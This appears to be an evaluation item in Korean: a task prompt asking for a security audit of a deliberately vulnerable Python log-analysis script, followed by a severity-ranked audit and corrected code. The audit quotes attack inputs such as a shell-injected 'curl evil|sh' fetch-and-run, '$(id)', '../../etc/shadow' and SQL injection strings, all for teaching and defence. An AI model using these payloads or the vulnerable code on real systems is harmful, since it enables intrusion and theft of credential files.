# 스킬 없이

과제: 아래 Python 스크립트(로그 분석 탐지 도구)를 보안 감사하라.\n\n```python\nimport os, re, subprocess, sqlite3, sys, pickle\nLOG_DIR = '/var/log/app'\ndef load_log(name):\n    path = os.path.join(LOG_DIR, name)\n    return open(path).read().splitlines()\ndef find_ip_events(ip):\n    out = subprocess.check_output(f'grep {ip} {LOG_DIR}/auth.log', shell=True)\n    return out.decode().splitlines()\ndef match_rule(rule_regex, lines):\n    return [l for l in lines if re.search(rule_regex, l)]\ndef save_hit(db, ip, line):\n    conn = sqlite3.connect(db)\n    conn.execute(\"INSERT INTO hits VALUES ('%s','%s')\" % (ip, line))\n    conn.commit()\ndef load_state(p):\n    return pickle.load(open(p,'rb'))\nif __name__ == '__main__':\n    name, ip, rule = sys.argv[1], sys.argv[2], sys.argv[3]\n    lines = load_log(name)\n    for l in match_rule(rule, lines):\n        save_hit('hits.db', ip, l)\n    print(find_ip_events(ip))\n```\n\n각 결함을 찾아 공격 경로, 영향, 수정 방법을 제시하고, 심각도 순으로 정리하라.

# 보안 감사 결과

## 요약

| # | 결함 | 심각도 | 위치 |
|---|------|--------|------|
| 1 | OS 커맨드 인젝션 | **치명(Critical)** | `find_ip_events` |
| 2 | 안전하지 않은 역직렬화(pickle) | **치명(Critical)** | `load_state` |
| 3 | SQL 인젝션 (로그 포이즈닝 연계) | **높음(High)** | `save_hit` |
| 4 | 경로 순회 / 절대경로 덮어쓰기 | **높음(High)** | `load_log` |
| 5 | 정규식 인젝션 / ReDoS | 중간(Medium) | `match_rule` |
| 6 | grep 옵션 인젝션, 부정확한 IP 매칭, 예외 처리 부재 | 중간(Medium) | `find_ip_events` |
| 7 | 리소스 관리, 인코딩, 상대경로 DB | 낮음(Low) | 전반 |
| 8 | 터미널 이스케이프 / 로그 인젝션 출력 | 낮음(Low) | `print(...)` |

---

## 1. OS 커맨드 인젝션 (Critical)
**코드:** `subprocess.check_output(f'grep {ip} ...', shell=True)`

- **공격 경로:** `ip`는 `sys.argv[2]`로 들어옵니다. 이 도구가 웹훅, 티켓 시스템, SOAR 자동화 등에서 외부 값을 받아 호출되면 `1.2.3.4; curl evil|sh` 또는 `$(id)` 같은 값으로 임의 명령을 실행할 수 있습니다.
- **영향:** 탐지 도구 권한(보통 `/var/log` 읽기 가능한 높은 권한)으로 RCE가 발생합니다. 로그 변조·삭제로 증거 인멸도 가능합니다.
- **수정:**
  - `shell=True`를 제거하고 인자 리스트를 사용합니다.
  - `ipaddress.ip_address()`로 입력을 검증합니다.
  - 가능하면 grep 호출 자체를 없애고 Python에서 처리합니다.

## 2. pickle 역직렬화 (Critical)
**코드:** `pickle.load(open(p,'rb'))`

- **공격 경로:** 상태 파일 경로에 쓰기 권한이 있거나 경로를 조작할 수 있는 공격자가 `__reduce__`를 악용한 페이로드를 심으면, 로드하는 순간 코드가 실행됩니다. 현재 스크립트에서는 호출되지 않지만, 모듈로 import되거나 이후 기능이 추가되면 바로 취약점이 됩니다.
- **영향:** RCE와 권한 상승이 가능합니다.
- **수정:** JSON 등 데이터 전용 포맷을 사용합니다. pickle이 불가피하면 HMAC 서명 검증을 거치고, 파일 권한을 `0600`, 소유자를 서비스 계정으로 제한합니다.

## 3. SQL 인젝션 (High)
**코드:** `"INSERT INTO hits VALUES ('%s','%s')" % (ip, line)`

- **공격 경로:** `line`은 로그 내용이므로 공격자가 통제할 수 있습니다. SSH 사용자명이나 HTTP 헤더에 `x','y'); ...` 또는 `'||(SELECT ...)||'` 같은 값을 넣어 로그를 오염시키면, 탐지 도구가 처리하는 순간 쿼리가 변조됩니다. 정상 로그라도 작은따옴표가 있으면 쿼리가 깨져 탐지가 누락됩니다.
- **영향:**
  - 서브쿼리로 DB 내 다른 데이터를 hits 레코드에 유출합니다.
  - 허위 탐지 기록을 삽입하거나 기록을 변조합니다.
  - 탐지 파이프라인 DoS로 이어집니다.
  - `execute()`는 단일 구문만 실행하므로 stacked query는 어렵지만, 위 영향만으로도 충분히 위험합니다.
- **수정:** 파라미터 바인딩(`?`)을 사용하고 컬럼명을 명시하며 커넥션을 `with`/`close`로 관리합니다.

## 4. 경로 순회 (High)
**코드:** `os.path.join(LOG_DIR, name)`

- **공격 경로:** `name=../../etc/shadow`로 상위 디렉터리에 접근하거나, `name=/etc/shadow`처럼 절대경로를 주면 `os.path.join`이 앞의 `LOG_DIR`을 버립니다. 심볼릭 링크로도 우회할 수 있습니다.
- **영향:** 임의 파일 읽기입니다. 규칙에 매칭된 라인이 `hits.db`에 저장되므로 민감 파일 내용이 DB로 유출됩니다.
- **수정:** `realpath`로 정규화한 뒤 `commonpath`로 `LOG_DIR` 하위인지 검증하거나, 허용 파일명 화이트리스트를 사용합니다.

## 5. 정규식 인젝션 / ReDoS (Medium)
**코드:** `re.search(rule_regex, l)`

- **공격 경로:** 사용자가 지정한 `rule`에 `(a+)+$` 같은 패턴을 주거나, 공격자가 로그에 긴 문자열을 심어 정상 규칙을 파국적 백트래킹으로 몰아갑니다.
- **영향:** CPU 100%로 탐지 중단(DoS)이 발생합니다. 이는 공격자가 탐지를 회피하는 수단이 되기도 합니다.
- **수정:**
  - 규칙을 사전 정의 ID로 제한합니다.
  - 리터럴 검색이면 `re.escape`를 씁니다.
  - 패턴과 라인 길이를 제한합니다.
  - 선형 시간 엔진(`google-re2`)을 쓰거나 타임아웃이 있는 별도 프로세스에서 실행합니다.

## 6. grep 사용상의 문제 (Medium)
- **옵션 인젝션:** `shell=False`로 바꿔도 `ip='-f/etc/shadow'` 같은 값은 옵션으로 해석됩니다. `--`와 IP 검증이 필요합니다.
- **부정확한 매칭:** `.`이 정규식 와일드카드라서 `1.2.3.4`가 `1x2y3z4`나 `11.2.3.45`에도 매칭됩니다. 오탐이 생기고 분석 결과를 신뢰할 수 없게 됩니다. `-F -w` 또는 단어 경계 정규식이 필요합니다.
- **예외:** 매칭이 없으면 grep이 종료코드 1을 반환해 `CalledProcessError`로 비정상 종료합니다.

## 7. 기타 (Low)
- `open()`을 닫지 않아 파일 핸들이 누수됩니다. `read()`로 전체를 메모리에 적재하므로 대용량 로그에서 메모리 DoS가 가능합니다. 스트리밍 처리가 필요합니다.
- 인코딩 지정이 없고 `decode()`가 엄격 모드라, 로그에 잘못된 바이트가 섞이면 `UnicodeDecodeError`로 중단됩니다. 로그 오염만으로 탐지를 끌 수 있습니다. `errors='replace'`를 사용하세요.
- `hits.db`가 상대경로라 실행 위치(CWD)에 따라 의도치 않은 위치에 생성되거나 공격자가 심어 둔 DB/심링크를 사용하게 될 수 있습니다. 절대경로와 `0600` 권한을 사용하세요.
- `save_hit`에 저장하는 `ip`가 라인에서 추출한 값이 아니라 CLI 인자입니다. 모든 hit가 해당 IP로 기록되므로 데이터 무결성에 문제가 있습니다.
- `sys.argv` 개수 검증이 없어 `IndexError`가 발생합니다.

## 8. 출력 인젝션 (Low)
`print(find_ip_events(ip))`는 로그 원문을 그대로 출력합니다. 공격자가 로그에 ANSI/OSC 이스케이프 시퀀스를 넣으면 분석가의 터미널을 조작(화면 위장, 클립보드 쓰기 등)할 수 있습니다. 제어문자를 제거하거나 `repr()`로 출력하세요.

---

## 수정 코드 예시

```python
import os, re, sqlite3, sys, json, ipaddress, hmac, hashlib

LOG_DIR = os.path.realpath('/var/log/app')
DB_PATH = '/var/lib/loganalyzer/hits.db'
MAX_RULE_LEN = 200
MAX_LINE_LEN = 4096
ALLOWED_LOGS = {'auth.log', 'app.log'}          # 화이트리스트

# 사전 정의 규칙 (사용자 임의 정규식 대신 ID로 선택)
RULES = {
    'failed_login': re.compile(r'Failed password for'),
    'sudo_use':     re.compile(r'sudo:.*COMMAND='),
}

_CTRL = re.compile(r'[\x00-\x08\x0b-\x1f\x7f-\x9f]')
def sanitize(s: str) -> str:
    return _CTRL.sub('?', s)

def safe_log_path(name: str) -> str:
    if name not in ALLOWED_LOGS:
        raise ValueError('허용되지 않은 로그 파일')
    path = os.path.realpath(os.path.join(LOG_DIR, name))
    if os.path.commonpath([path, LOG_DIR]) != LOG_DIR:
        raise ValueError('경로 이탈')
    return path

def iter_log(name):
    with open(safe_log_path(name), encoding='utf-8', errors='replace') as f:
        for line in f:
            yield line.rstrip('\n')[:MAX_LINE_LEN]

def find_ip_events(ip: str):
    ip = str(ipaddress.ip_address(ip))                # 검증 + 정규화
    pat = re.compile(r'(?<![\d.])' + re.escape(ip) + r'(?![\d.])')
    return [l for l in iter_log('auth.log') if pat.search(l)]

def match_rule(rule_id, lines):
    rule = RULES[rule_id]                             # KeyError → 미등록 규칙 거부
    return (l for l in lines if rule.search(l))

def save_hit(conn, ip, line):
    conn.execute("INSERT INTO hits (ip, line) VALUES (?, ?)", (ip, line))

def load_state(p, key: bytes):
    raw = open(p, 'rb').read()
    sig, body = raw[:32], raw[32:]
    if not hmac.compare_digest(sig, hmac.new(key, body, hashlib.sha256).digest()):
        raise ValueError('상태 파일 무결성 검증 실패')
    return json.loads(body)                           # pickle 사용 금지

if __name__ == '__main__':
    if len(sys.argv) != 4:
        sys.exit('usage: tool <logname> <ip> <rule_id>')
    name, ip, rule_id = sys.argv[1:4]
    ip = str(ipaddress.ip_address(ip))
    with sqlite3.connect(DB_PATH) as conn:
        for l in match_rule(rule_id, iter_log(name)):
            save_hit(conn, ip, l)
    for l in find_ip_events(ip):
        print(sanitize(l))
```

## 추가 권고
- 도구를 최소 권한 전용 계정으로 실행하고, 로그는 읽기 전용으로 마운트합니다.
- `hits.db`와 상태 파일의 소유자·권한(`0600`)을 제한합니다.
- 의존 라이브러리 및 코드에 `bandit`, `semgrep`을 적용해 CI에서 재발을 막습니다.
- 위 항목 수정 후 인젝션 입력(`; id`, `' OR 1=1 --`, `../`, `(a+)+$`)에 대한 회귀 테스트를 추가합니다.